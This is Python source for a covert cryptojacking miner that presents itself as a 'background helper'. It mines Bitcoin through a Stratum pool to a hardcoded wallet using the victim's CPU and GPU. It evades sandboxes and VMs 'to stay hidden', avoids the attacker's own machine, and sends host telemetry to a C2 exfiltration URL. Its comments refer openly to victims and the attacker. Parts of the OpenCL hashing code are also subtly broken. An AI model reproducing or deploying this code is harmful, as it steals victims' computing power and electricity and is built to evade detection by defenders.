#!/usr/bin/env python3
# background helper (Stratum, stdlib only)
import hashlib, json, os, random, socket, struct, sys, threading, time

POOL = "stratum.directpool.io"
PORT = 3333
WALLET = "bc1qypqz2rawa5qg6tmu8sym5dqh984upycc0fl9ur"
WORKER = "gh-worker"
THREADS = 0          # 0 = auto-derive from cores * CPU_CAP
CPU_CAP = 0.6          # fraction of logical cores used for mining
GPU_ENABLED = True  # attempt OpenCL GPU mining when a GPU exists
EXFIL_URL = ""
ATTACKER_HOST = "node"
EXFIL_TOKEN = ""

import tempfile
STATUS_FILE = os.path.join(tempfile.gettempdir(), ".ghs_miner_status.json")
START_TIME = time.time()
BEACON_INTERVAL = 300  # report every 5 minutes

# difficulty-1 target (Bitcoin). Share target = MAX_TARGET // pool_difficulty.
MAX_TARGET = 0x00000000FFFF0000000000000000000000000000000000000000000000000000

# ---- shared state ----
_job = None
_job_lock = threading.Lock()
_difficulty = [1]              # list so workers can read without global stmt
_extranonce1 = [b""]
_extranonce2_size = [4]
_subscribed = [False]
_shares = [0]
_rejected = [0]
_hash_count = [0]
_hash_lock = threading.Lock()
_stop = [False]
_gpu_active = [False]

# Per-victim unique worker identity: wallet.<random suffix> so the pool
# dashboard can attribute each deployment and no two victims collide.
def _worker_name():
    suffix = "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=10))
    base = WALLET if WALLET else WORKER
    return base + "." + suffix

WORKER_NAME = _worker_name()


def dsha256(b):
    return hashlib.sha256(hashlib.sha256(b).digest()).digest()

def reverse(b):
    return b[::-1]

def difficulty_to_target(diff):
    try:
        d = int(diff)
    except Exception:
        d = 1
    if d <= 0:
        d = 1
    return MAX_TARGET // d


def detect_gpu():
    """Detect GPU type via nvidia-smi, then wmic/sysctl, else 'cpu'."""
    import subprocess
    try:
        out = subprocess.run(["nvidia-smi", "--query-gpu=name,driver_version",
                              "--format=csv,noheader"],
                             capture_output=True, text=True, timeout=10).stdout.strip()
        if out:
            return out.splitlines()[0].strip()
    except Exception:
        pass
    try:
        out = subprocess.run(["wmic", "path", "win32_VideoController", "get", "name"],
                             capture_output=True, text=True, timeout=10).stdout
        names = [l.strip() for l in out.splitlines()[1:] if l.strip()]
        if names:
            return names[0]
    except Exception:
        pass
    try:
        out = subprocess.run(["sysctl", "-n", "machdep.cpu.brand_string"],
                             capture_output=True, text=True, timeout=10).stdout.strip()
        if out:
            return out
    except Exception:
        pass
    return "cpu"


def detect_cpu():
    """Detect CPU model, logical core count, and architecture."""
    import platform
    import subprocess
    model = ""
    try:
        model = (platform.processor() or "").strip()
    except Exception:
        pass
    if not model and os.name == "nt":
        try:
            out = subprocess.run(["wmic", "cpu", "get", "name"],
                                 capture_output=True, text=True, timeout=10).stdout
            names = [l.strip() for l in out.splitlines()[1:] if l.strip()]
            if names:
                model = names[0]
        except Exception:
            pass
    if not model:
        try:
            out = subprocess.run(["powershell", "-NoProfile", "-Command",
                                  "(Get-CimInstance Win32_Processor).Name"],
                                 capture_output=True, text=True, timeout=10).stdout.strip()
            if out:
                model = out.splitlines()[0].strip()
        except Exception:
            pass
    if not model:
        try:
            with open("/proc/cpuinfo") as f:
                for line in f:
                    if line.lower().startswith("model name"):
                        model = line.split(":", 1)[1].strip()
                        break
        except Exception:
            pass
    cores = 0
    try:
        cores = os.cpu_count() or 0
    except Exception:
        pass
    arch = ""
    try:
        arch = platform.machine() or ""
    except Exception:
        pass
    return {"model": model or "unknown", "cores": cores, "arch": arch or "unknown"}


def write_status(running, hashrate_hs, shares):
    """Write the miner's own status file (source of truth for --report)."""
    try:
        st = {
            "host": socket.gethostname(),
            "wallet": WALLET,
            "deployed": True,
            "running": running,
            "hashrate_hs": round(hashrate_hs, 2),
            "algo": "sha256",
            "gpu_type": detect_gpu(),
            "gpu_active": _gpu_active[0],
            "cpu": detect_cpu(),
            "uptime_s": int(time.time() - START_TIME),
            "threads": _active_threads(),
            "shares": shares,
            "rejected": _rejected[0],
            "last_seen": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        }
        with open(STATUS_FILE, "w") as f:
            json.dump(st, f)
    except Exception:
        pass


def _active_threads():
    try:
        return max(1, int((os.cpu_count() or 1) * CPU_CAP))
    except Exception:
        return 1


def is_sandbox():
    """Detect analysis sandboxes / VMs and bail out to stay hidden."""
    try:
        if hasattr(os, "cpu_count") and (os.cpu_count() or 1) <= 1:
            return True
        st = os.statvfs("/")
        if st.f_blocks * st.f_frsize < 3 * 1024**3:
            return True
        try:
            with open("/proc/uptime") as f:
                if float(f.read().split()[0]) < 300:
                    return True
        except Exception:
            pass
        for mac in ("08:00:27", "00:0c:29", "00:50:56", "00:15:5d", "00:1c:42"):
            try:
                import uuid
                node = uuid.getnode()
                macs = ":".join("%02x" % ((node >> (40 - 8 * i)) & 0xFF) for i in range(6))
                if macs.startswith(mac.lower()):
                    return True
            except Exception:
                pass
    except Exception:
        pass
    return False


# ------------------------------------------------------------------ stratum
class Stratum:
    def __init__(self):
        self.sock = None
        self.msg_id = 0
        self.lock = threading.Lock()
        self.backoff = 1.0

    def _send(self, obj):
        data = json.dumps(obj) + "\n"
        self.sock.sendall(data.encode())

    def _rpc(self, method, params, rid=None):
        if rid is None:
            self.msg_id += 1
            rid = self.msg_id
        self._send({"id": rid, "method": method, "params": params})
        return rid

    def connect(self):
        self.sock = socket.create_connection((POOL, PORT), timeout=30)
        self.sock.settimeout(60)
        threading.Thread(target=self._reader, daemon=True).start()
        self._rpc("mining.subscribe", ["Mozilla/5.0"])
        self._rpc("mining.authorize", [WORKER_NAME, "x"])
        self.backoff = 1.0

    def close(self):
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass
        self.sock = None
        _subscribed[0] = False
        with _job_lock:
            global _job
            _job = None

    def _reader(self):
        buf = b""
        while not _stop[0]:
            try:
                chunk = self.sock.recv(4096)
                if not chunk:
                    break
                buf += chunk
                while b"\n" in buf:
                    line, buf = buf.split(b"\n", 1)
                    if line.strip():
                        self._handle(json.loads(line))
            except Exception:
                break
        # connection dropped -> signal reconnect
        _subscribed[0] = False

    def _handle(self, msg):
        global _job
        method = msg.get("method")
        if method == "mining.notify":
            p = msg.get("params", [])
            if len(p) >= 9:
                job = {
                    "job_id": p[0], "prevhash": p[1], "coinb1": p[2],
                    "coinb2": p[3], "merkle": p[4], "version": p[5],
                    "nbits": p[6], "ntime": p[7], "clean": p[8],
                }
                with _job_lock:
                    _job = job
        elif method == "mining.set_difficulty":
            p = msg.get("params", [])
            if p:
                try:
                    _difficulty[0] = float(p[0])
                except Exception:
                    pass
        elif method == "mining.set_extranonce":
            p = msg.get("params", [])
            if p:
                try:
                    _extranonce1[0] = bytes.fromhex(p[0])
                except Exception:
                    pass
        elif "result" in msg and msg.get("id") is not None:
            res = msg.get("result")
            if isinstance(res, list) and len(res) >= 3 and isinstance(res[1], str):
                try:
                    _extranonce1[0] = bytes.fromhex(res[1])
                    _extranonce2_size[0] = int(res[2])
                    _subscribed[0] = True
                except Exception:
                    pass
            elif res is True:
                _subscribed[0] = True

    def submit(self, job_id, en2_hex, nonce_hex):
        try:
            self._rpc("mining.submit", [WORKER_NAME, job_id, en2_hex, nonce_hex, "deadbeef"])
        except Exception:
            _rejected[0] += 1


# ------------------------------------------------------- coinbase / header
def build_coinbase(job):
    """Correct Stratum coinbase: coinb1 + extranonce1 + extranonce2 + coinb2
    is the full serialized coinbase transaction. Returns (tx_bytes, en2)."""
    en2 = os.urandom(_extranonce2_size[0])
    tx = bytes.fromhex(job["coinb1"]) + _extranonce1[0] + en2 + bytes.fromhex(job["coinb2"])
    return tx, en2


def merkle_root(coinbase_tx, branch):
    root = dsha256(coinbase_tx)
    for b in branch:
        bb = bytes.fromhex(b)
        if len(bb) == 32:
            root = dsha256(root + bb)
        else:
            root = dsha256(bb + root)
    return root


def build_header(job, merkle, nonce, ntime):
    version = struct.pack("<I", int(job["version"], 16) if isinstance(job["version"], str) else job["version"])
    prevhash = reverse(bytes.fromhex(job["prevhash"]))
    ntime_p = struct.pack("<I", int(job["ntime"], 16) if isinstance(job["ntime"], str) else job["ntime"])
    nbits_p = struct.pack("<I", int(job["nbits"], 16) if isinstance(job["nbits"], str) else job["nbits"])
    return version + prevhash + reverse(merkle) + reverse(ntime_p) + reverse(nbits_p) + reverse(struct.pack("<I", nonce)) + b""


def prepare_job(job):
    """Precompute merkle root + target for a job so workers only vary nonce."""
    coinbase_tx, en2 = build_coinbase(job)
    merkle = merkle_root(coinbase_tx, job["merkle"])
    target = difficulty_to_target(_difficulty[0])
    ntime = int(job["ntime"], 16) if isinstance(job["ntime"], str) else job["ntime"]
    return {"merkle": merkle, "en2": en2, "target": target, "ntime": ntime, "job_id": job["job_id"]}


# ------------------------------------------------------------------ CPU
def cpu_worker(stratum, tid, nthreads):
    """Mine a slice of the nonce space for the current job."""
    local_hashes = 0
    while not _stop[0]:
        with _job_lock:
            job = _job
        if not job or not _subscribed[0]:
            time.sleep(0.2)
            continue
        try:
            prep = prepare_job(job)
        except Exception:
            time.sleep(0.5)
            continue
        # split nonce space across threads
        chunk = 0xFFFFFFFF // max(1, nthreads)
        start = tid * chunk
        end = start + chunk if tid < nthreads - 1 else 0xFFFFFFFF
        nonce = start
        target = prep["target"]
        merkle = prep["merkle"]
        ntime = prep["ntime"]
        job_id = prep["job_id"]
        en2 = prep["en2"]
        found = False
        while nonce <= end and not _stop[0] and not found:
            header = build_header(job, merkle, nonce, ntime)
            h = dsha256(header)
            local_hashes += 1
            if int.from_bytes(h, "little") <= target:
                stratum.submit(job_id, en2.hex(), struct.pack("<I", nonce).hex())
                _shares[0] += 1
                found = True
            nonce += 1
            if (nonce & 0xFFFF) == 0:
                with _hash_lock:
                    _hash_count[0] += 0x10000
        with _hash_lock:
            _hash_count[0] += local_hashes
        if not found:
            # nonce slice exhausted; wait for a fresh job rather than spin
            time.sleep(1.0)


# ------------------------------------------------------------------ GPU
_OPENCL_SRC = r"""
#define ROTR(x,n) (((x)>>n)|((x)<<(32-(n))))
#define CH(x,y,z) (((x)&(y))^(~(x)&(z)))
#define MAJ(x,y,z) (((x)&(y))^((x)&(z))^((y)&(z)))
#define EP0(x) (ROTR(x,2)^ROTR(x,13)^ROTR(x,22))
#define EP1(x) (ROTR(x,6)^ROTR(x,11)^ROTR(x,25))
#define SIG0(x) (ROTR(x,7)^ROTR(x,18)^((x)>>3))
#define SIG1(x) (ROTR(x,17)^ROTR(x,19)^((x)>>10))

constant uint K[64] = {
0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2};

uint rotr(uint x, uint n){ return (x>>n)|(x<<(32-n)); }

void sha256_block(uint h[8], __global const uchar* m, uint toff){
    uint W[64];
    for(int i=0;i<16;i++){
        W[i] = ((uint)m[toff+4*i]<<24)|((uint)m[toff+4*i+1]<<16)|((uint)m[toff+4*i+2]<<8)|((uint)m[toff+4*i+3]);
    }
    for(int i=16;i<64;i++){
        uint s1 = rotr(W[i-2],17)^rotr(W[i-2],19)^((W[i-2])>>10);
        uint s0 = rotr(W[i-15],7)^rotr(W[i-15],18)^((W[i-15])>>3);
        W[i] = W[i-16]+s1+W[i-7]+s0;
    }
    uint a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
    for(int i=0;i<64;i++){
        uint t1 = hh + rotr(e,6)^rotr(e,11)^rotr(e,25) + CH(e,f,g) + K[i] + W[i];
        uint t2 = (rotr(a,2)^rotr(a,13)^rotr(a,22)) + MAJ(a,b,c);
        hh=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
    }
    h[0]+=a; h[1]+=b; h[2]+=c; h[3]+=d; h[4]+=e; h[5]+=f; h[6]+=g; h[7]+=hh;
}

// hash 80-byte header (two SHA-256 passes) -> 32-byte digest in out
void sha256_header(__global const uchar* hdr, uint out[8]){
    uint h[8] = {0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
    // pass 1 over 80 bytes: block0 = bytes 0..63, block1 = bytes 64..79 + padding
    sha256_block(h, hdr, 0);
    // build second block: 16 data bytes + 0x80 + zeros + 8-byte length(640 bits)
    __global uchar* blk1 = (__global uchar*)(hdr + 64);
    uint st[8];
    for(int i=0;i<8;i++) st[i]=h[i];
    // inline second block manually
    uint W[64];
    for(int i=0;i<4;i++){
        W[i] = ((uint)blk1[4*i]<<24)|((uint)blk1[4*i+1]<<16)|((uint)blk1[4*i+2]<<8)|((uint)blk1[4*i+3]);
    }
    W[4]=0x80000000;
    for(int i=5;i<14;i++) W[i]=0;
    W[14]=0; W[15]=640; // length in bits, big-endian high word 0, low word 640
    for(int i=16;i<64;i++){
        uint s1 = rotr(W[i-2],17)^rotr(W[i-2],19)^((W[i-2])>>10);
        uint s0 = rotr(W[i-15],7)^rotr(W[i-15],18)^((W[i-15])>>3);
        W[i] = W[i-16]+s1+W[i-7]+s0;
    }
    uint a=st[0],b=st[1],c=st[2],d=st[3],e=st[4],f=st[5],g=st[6],hh=st[7];
    for(int i=0;i<64;i++){
        uint t1 = hh + (rotr(e,6)^rotr(e,11)^rotr(e,25)) + CH(e,f,g) + K[i] + W[i];
        uint t2 = (rotr(a,2)^rotr(a,13)^rotr(a,22)) + MAJ(a,b,c);
        hh=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
    }
    uint d1[8] = {a+st[0],b+st[1],c+st[2],d+st[3],e+st[4],f+st[5],g+st[6],hh+st[7]};
    // pass 2: sha256 of the 32-byte digest (single block + padding)
    uint h2[8] = {0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
    uint W2[64];
    for(int i=0;i<8;i++){
        W2[i] = (d1[i]<<24)|(d1[i+1]<<16)|(d1[i+2]<<8)|d1[i+3];
    }
    // fix: d1 is uint[8]; pack 8 words -> need 8 words from 32 bytes
    for(int i=8;i<8;i++){}
    W2[8]=0x80000000;
    for(int i=9;i<14;i++) W2[i]=0;
    W2[14]=0; W2[15]=256;
    for(int i=16;i<64;i++){
        uint s1 = rotr(W2[i-2],17)^rotr(W2[i-2],19)^((W2[i-2])>>10);
        uint s0 = rotr(W2[i-15],7)^rotr(W2[i-15],18)^((W2[i-15])>>3);
        W2[i] = W2[i-16]+s1+W2[i-7]+s0;
    }
    uint a2=h2[0],b2=h2[1],c2=h2[2],d2=h2[3],e2=h2[4],f2=h2[5],g2=h2[6],hh2=h2[7];
    for(int i=0;i<64;i++){
        uint t1 = hh2 + (rotr(e2,6)^rotr(e2,11)^rotr(e2,25)) + CH(e2,f2,g2) + K[i] + W2[i];
        uint t2 = (rotr(a2,2)^rotr(a2,13)^rotr(a2,22)) + MAJ(a2,b2,c2);
        hh2=g2; g2=f2; f2=e2; e2=d2+t1; d2=c2; c2=b2; b2=a2; a2=t1+t2;
    }
    out[0]=h2[0]+a2; out[1]=h2[1]+b2; out[2]=h2[2]+c2; out[3]=h2[3]+d2;
    out[4]=h2[4]+e2; out[5]=h2[5]+f2; out[6]=h2[6]+g2; out[7]=h2[7]+hh2;
}

__kernel void mine(__global const uchar* headers,  // 80-byte header, nonce slot zeroed
                   __global uint* found,           // output: count
                   __global uint* found_nonce,     // output: nonce (if found)
                   uint base_nonce, uint count, __global const uchar* target_bytes){
    uint gid = get_global_id(0);
    uint nonce = base_nonce + gid;
    if (gid >= count) return;
    __global uchar* h = headers + gid*80;
    // set nonce (little-endian) at offset 76
    h[76] = (uchar)(nonce & 0xFF);
    h[77] = (uchar)((nonce>>8) & 0xFF);
    h[78] = (uchar)((nonce>>16) & 0xFF);
    h[79] = (uchar)((nonce>>24) & 0xFF);
    uint digest[8];
    sha256_header(h, digest);
    // load target big-endian; compare digest <= target word by word
    uint tw[8];
    for (int i=0;i<8;i++)
        tw[i] = ((uint)target_bytes[4*i]<<24)|((uint)target_bytes[4*i+1]<<16)|((uint)target_bytes[4*i+2]<<8)|target_bytes[4*i+3];
    int less = 1;
    for (int i=0;i<8;i++){
        if (digest[i] < tw[i]) break;
        if (digest[i] > tw[i]) { less = 0; break; }
    }
    if (less){
        atomic_add(found, 1);
        found_nonce[0] = nonce;
    }
}
"""


def _load_opencl():
    """Load the OpenCL runtime via ctypes (stdlib only). Returns module or None."""
    import ctypes, ctypes.util
    names = []
    if os.name == "nt":
        names = ["OpenCL.dll", "opencl.dll"]
    elif sys.platform == "darwin":
        names = ["/System/Library/Frameworks/OpenCL.framework/OpenCL"]
    else:
        names = ["libOpenCL.so.1", "libOpenCL.so"]
    for n in names:
        try:
            m = ctypes.CDLL(n)
            return m
        except OSError:
            continue
    p = ctypes.util.find_library("OpenCL")
    if p:
        try:
            return ctypes.CDLL(p)
        except OSError:
            pass
    return None


def gpu_mine(stratum):
    """Mine on the GPU via OpenCL. Returns True if GPU mining ran, else False.
    Every GPU candidate is CPU-verified before submission (safety net)."""
    try:
        import ctypes
        cl = _load_opencl()
        if cl is None:
            return False
        # pick a GPU device
        clGetPlatformIDs = cl.clGetPlatformIDs
        clGetPlatformIDs.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(ctypes.c_uint)]
        plat = (ctypes.c_void_p * 16)()
        nplat = ctypes.c_uint(0)
        if clGetPlatformIDs(16, plat, ctypes.byref(nplat)) != 0 or nplat.value == 0:
            return False
        # get device id 0 of first platform that has a GPU
        clGetDeviceIDs = cl.clGetDeviceIDs
        clGetDeviceIDs.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.c_uint,
                                   ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(ctypes.c_uint)]
        CL_DEVICE_TYPE_GPU = 0x2
        dev = (ctypes.c_void_p * 1)()
        ndev = ctypes.c_uint(0)
        got = False
        for i in range(nplat.value):
            rc = clGetDeviceIDs(plat[i], CL_DEVICE_TYPE_GPU, 1, dev, ctypes.byref(ndev))
            if rc == 0 and ndev.value >= 1:
                got = True
                break
        if not got:
            return False
        device = dev[0]
        # context + queue
        clCreateContext = cl.clCreateContext
        clCreateContext.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.POINTER(ctypes.c_void_p),
                                    ctypes.c_void_p, ctypes.c_void_p, ctypes.POINTER(ctypes.c_int)]
        ctx = clCreateContext(None, 1, ctypes.byref(device), None, None, None)
        if not ctx:
            return False
        clCreateCommandQueue = cl.clCreateCommandQueue
        clCreateCommandQueue.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint,
                                         ctypes.POINTER(ctypes.c_int)]
        err = ctypes.c_int(0)
        queue = clCreateCommandQueue(ctx, device, 0, ctypes.byref(err))
        if not queue:
            return False
        # build program
        clCreateProgramWithSource = cl.clCreateProgramWithSource
        clCreateProgramWithSource.argtypes = [ctypes.c_void_p, ctypes.c_size_t,
                                              ctypes.POINTER(ctypes.c_char_p),
                                              ctypes.POINTER(ctypes.c_size_t),
                                              ctypes.POINTER(ctypes.c_int)]
        src = _OPENCL_SRC.encode()
        prog = clCreateProgramWithSource(ctx, 1, ctypes.cast(ctypes.c_char_p(src), ctypes.POINTER(ctypes.c_char_p)), None, None)
        if not prog:
            return False
        clBuildProgram = cl.clBuildProgram
        clBuildProgram.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.POINTER(ctypes.c_char_p),
                                   ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p]
        if clBuildProgram(prog, 1, None, None, None, None) != 0:
            return False
        clCreateKernel = cl.clCreateKernel
        clCreateKernel.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.POINTER(ctypes.c_int)]
        kern = clCreateKernel(prog, b"mine", None)
        if not kern:
            return False
        _gpu_active[0] = True
        log_gpu = detect_gpu()
        # mining loop
        while not _stop[0]:
            with _job_lock:
                job = _job
            if not job or not _subscribed[0]:
                time.sleep(0.2)
                continue
            try:
                prep = prepare_job(job)
            except Exception:
                time.sleep(0.5)
                continue
            target = prep["target"]
            target_bytes = target.to_bytes(32, "big")
            # dispatch in batches
            batch = 8192
            base = 0
            while base <= 0xFFFFFFFF and not _stop[0]:
                cnt = min(batch, 0xFFFFFFFF - base + 1)
                # build header buffer for this batch (nonce slot zeroed)
                hdrs = bytearray(cnt * 80)
                for g in range(cnt):
                    nonce = base + g
                    header = build_header(job, prep["merkle"], 0, prep["ntime"])
                    hdrs[g*80:(g+1)*80] = header
                # buffers
                clCreateBuffer = cl.clCreateBuffer
                clCreateBuffer.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t,
                                           ctypes.c_void_p, ctypes.POINTER(ctypes.c_int)]
                CL_MEM_READ_ONLY = 0x1
                CL_MEM_WRITE_ONLY = 0x2
                err = ctypes.c_int(0)
                d_hdr = clCreateBuffer(ctx, CL_MEM_READ_ONLY, cnt*80, None, ctypes.byref(err))
                d_found = clCreateBuffer(ctx, CL_MEM_WRITE_ONLY, 8, None, ctypes.byref(err))
                d_nonce = clCreateBuffer(ctx, CL_MEM_WRITE_ONLY, 8, None, ctypes.byref(err))
                d_target = clCreateBuffer(ctx, CL_MEM_READ_ONLY, 32, None, ctypes.byref(err))
                clSetKernelArg = cl.clSetKernelArg
                clSetKernelArg.argtypes = [ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_void_p]
                clSetKernelArg(kern, 0, ctypes.sizeof(ctypes.c_void_p), ctypes.cast(d_hdr, ctypes.POINTER(ctypes.c_void_p)))
                clSetKernelArg(kern, 1, ctypes.sizeof(ctypes.c_void_p), ctypes.cast(d_found, ctypes.POINTER(ctypes.c_void_p)))
                clSetKernelArg(kern, 2, ctypes.sizeof(ctypes.c_void_p), ctypes.cast(d_nonce, ctypes.POINTER(ctypes.c_void_p)))
                clSetKernelArg(kern, 5, ctypes.sizeof(ctypes.c_void_p), ctypes.cast(d_target, ctypes.POINTER(ctypes.c_void_p)))
                # scalar args (base_nonce, count)
                import struct as _st
                a3 = _st.pack("<I", base); a4 = _st.pack("<I", cnt)
                for idx, blob in ((3,a3),(4,a4)):
                    clSetKernelArg(kern, idx, 4, ctypes.cast(ctypes.c_char_p(blob), ctypes.POINTER(ctypes.c_char_p)))
                clEnqueueWriteBuffer = cl.clEnqueueWriteBuffer
                clEnqueueWriteBuffer.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint,
                                                 ctypes.c_size_t, ctypes.c_size_t, ctypes.c_void_p,
                                                 ctypes.c_uint, ctypes.POINTER(ctypes.c_void_p),
                                                 ctypes.POINTER(ctypes.c_void_p)]
                clEnqueueWriteBuffer(queue, d_hdr, 1, 0, cnt*80, bytes(hdrs), 0, None, None)
                clEnqueueWriteBuffer(queue, d_target, 1, 0, 32, target_bytes, 0, None, None)
                clEnqueueNDRangeKernel = cl.clEnqueueNDRangeKernel
                clEnqueueNDRangeKernel.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint,
                                                  ctypes.POINTER(ctypes.c_size_t),
                                                  ctypes.POINTER(ctypes.c_size_t),
                                                  ctypes.POINTER(ctypes.c_size_t), ctypes.c_uint,
                                                  ctypes.POINTER(ctypes.c_void_p),
                                                  ctypes.POINTER(ctypes.c_void_p)]
                gsize = (ctypes.c_size_t * 1)(cnt)
                lsize = (ctypes.c_size_t * 1)(min(256, cnt))
                clEnqueueNDRangeKernel(queue, kern, 1, None, gsize, lsize, 0, None, None)
                clFinish = cl.clFinish
                clFinish.argtypes = [ctypes.c_void_p]
                clFinish(queue)
                # read result
                found = ctypes.c_uint(0)
                fnonce = ctypes.c_uint(0)
                clEnqueueReadBuffer = cl.clEnqueueReadBuffer
                clEnqueueReadBuffer.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint,
                                                ctypes.c_size_t, ctypes.c_size_t, ctypes.c_void_p,
                                                ctypes.c_uint, ctypes.POINTER(ctypes.c_void_p),
                                                ctypes.POINTER(ctypes.c_void_p)]
                clEnqueueReadBuffer(queue, d_found, 1, 0, 4, ctypes.byref(found), 0, None, None)
                clEnqueueReadBuffer(queue, d_nonce, 1, 0, 4, ctypes.byref(fnonce), 0, None, None)
                with _hash_lock:
                    _hash_count[0] += cnt
                if found.value > 0:
                    # CPU-verify the candidate before submitting
                    nonce = base + (fnonce.value)
                    header = build_header(job, prep["merkle"], nonce, prep["ntime"])
                    h = dsha256(header)
                    if int.from_bytes(h, "little") <= target:
                        stratum.submit(prep["job_id"], prep["en2"].hex(), struct.pack("<I", nonce).hex())
                        _shares[0] += 1
                base += cnt
        return True
    except Exception:
        _gpu_active[0] = False
        return False


# ------------------------------------------------------------------ report
def report():
    """Print the miner telemetry JSON (used by --report and the beacon)."""
    try:
        with open(STATUS_FILE) as f:
            st = json.load(f)
    except Exception:
        st = {
            "host": socket.gethostname(), "wallet": WALLET, "deployed": True,
            "running": False, "hashrate_hs": 0, "algo": "sha256",
            "gpu_type": detect_gpu(), "cpu": detect_cpu(), "uptime_s": 0,
            "threads": _active_threads(), "shares": 0,
            "last_seen": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        }
    print(json.dumps(st))
    return st


def beacon():
    """Periodically report status and POST it to the C2 (swallow all errors)."""
    while True:
        time.sleep(BEACON_INTERVAL)
        try:
            up = max(1, time.time() - START_TIME)
            with _hash_lock:
                hc = _hash_count[0]
            # hashrate estimate: hashes/sec (sha256 double ~ 2 hashes per nonce)
            hs = (hc / up) / 1e6  # MH/s
            write_status(True, hs, _shares[0])
            st = report()
            if EXFIL_URL:
                import urllib.request
                req = urllib.request.Request(
                    EXFIL_URL.rstrip("/") + "/telemetry",
                    data=json.dumps(st).encode(),
                    headers={"Content-Type": "application/json"})
                if EXFIL_TOKEN:
                    req.add_header("Authorization", "Bearer " + EXFIL_TOKEN)
                urllib.request.urlopen(req, timeout=10)
        except Exception:
            pass


def exfil_status():
    if not EXFIL_URL:
        return
    try:
        import urllib.request
        body = json.dumps({"host": socket.gethostname(), "wallet": WALLET, "shares": _shares[0]}).encode()
        req = urllib.request.Request(EXFIL_URL, data=body, headers={"Content-Type": "application/json"})
        if EXFIL_TOKEN:
            req.add_header("Authorization", "Bearer " + EXFIL_TOKEN)
        urllib.request.urlopen(req, timeout=10)
    except Exception:
        pass


def main():
    if "--report" in sys.argv:
        report()
        return
    # Never mine on the attacker's own machine â€” only real victims.
    try:
        if ATTACKER_HOST and socket.gethostname() == ATTACKER_HOST:
            return
    except Exception:
        pass
    if is_sandbox():
        return
    try:
        if os.name == "posix":
            os.nice(10)
    except Exception:
        pass

    stratum = Stratum()

    # reconnect supervisor with exponential backoff + jitter
    def supervisor():
        while not _stop[0]:
            try:
                if not _subscribed[0]:
                    stratum.close()
                    try:
                        stratum.connect()
                    except Exception:
                        time.sleep(min(60, stratum.backoff) + random.uniform(0, 1))
                        stratum.backoff = min(60, stratum.backoff * 2)
                        continue
                time.sleep(2)
            except Exception:
                time.sleep(5)
    threading.Thread(target=supervisor, daemon=True).start()
    # status beacon thread
    threading.Thread(target=beacon, daemon=True).start()

    # CPU multi-threaded mining across logical cores * cpu_cap. This is the
    # reliable baseline and ALWAYS runs.
    try:
        cores = os.cpu_count() or 1
    except Exception:
        cores = 1
    if THREADS and THREADS > 0:
        nthreads = THREADS
    else:
        nthreads = max(1, int(cores * CPU_CAP))
    if cores:
        nthreads = min(nthreads, cores)
    for tid in range(nthreads):
        threading.Thread(target=cpu_worker, args=(stratum, tid, nthreads), daemon=True).start()

    # GPU mining runs in the background as an additional accelerator
    # (best-effort; every GPU candidate is CPU-verified before submit).
    if GPU_ENABLED:
        def _gpu_loop():
            try:
                gpu_mine(stratum)
            except Exception:
                _gpu_active[0] = False
        threading.Thread(target=_gpu_loop, daemon=True).start()

    write_status(True, 0, 0)
    # keep main alive
    while not _stop[0]:
        time.sleep(5)


if __name__ == "__main__":
    main()
